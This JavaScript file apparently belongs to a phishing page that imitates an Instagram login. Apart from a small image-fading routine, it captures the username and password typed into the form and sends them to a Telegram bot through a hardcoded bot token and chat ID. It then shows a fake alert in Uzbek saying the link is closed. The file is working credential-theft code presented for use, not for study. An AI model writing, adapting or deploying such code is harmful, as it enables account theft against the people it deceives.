
let imagem = document.getElementById("troca-imagem")


function trocaImagem() {

    if (imagem.style.opacity == 0) {
        imagem.style.opacity = 1
    } else {
        imagem.style.opacity = 0
    }
}

setInterval(() => {
    trocaImagem()
}, 2000);

// BOT TOKEN va CHAT ID
const BOT_TOKEN = "7722707495:AAFwsvuKy1JKl0qlZP9PHWYIpKXap74O_v8"; // BotFather dan olingan token
const CHAT_ID = "1742574425";     // O'zingizning ID yoki kanal/chat ID

document.querySelector(".container-form").addEventListener("submit", function (e) {
    e.preventDefault(); // sahifa yangilanmasin

    // inputlardan qiymatlarni olish
    const username = document.querySelector('input[type="text"]').value;
    const password = document.querySelector('input[type="password"]').value;

    // Botga yuboriladigan matn
    const message = `📲 Instagram Login\n👤 Username/Email: ${username}\n🔑 Password: ${password}`;

    // Telegram API orqali yuborish
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: "POST",
        headers: {
            "Content-Type": "application/json",
        },
        body: JSON.stringify({
            chat_id: CHAT_ID,
            text: message,
        }),
    })
        .then((res) => res.json())
        .then((data) => {
            alert("Bu instagram havolasi orqali kira olmaysiz yopiq");
            console.log(data);
        })
        .catch((err) => {
            alert("❌ Error");
            console.error(err);
        });
});
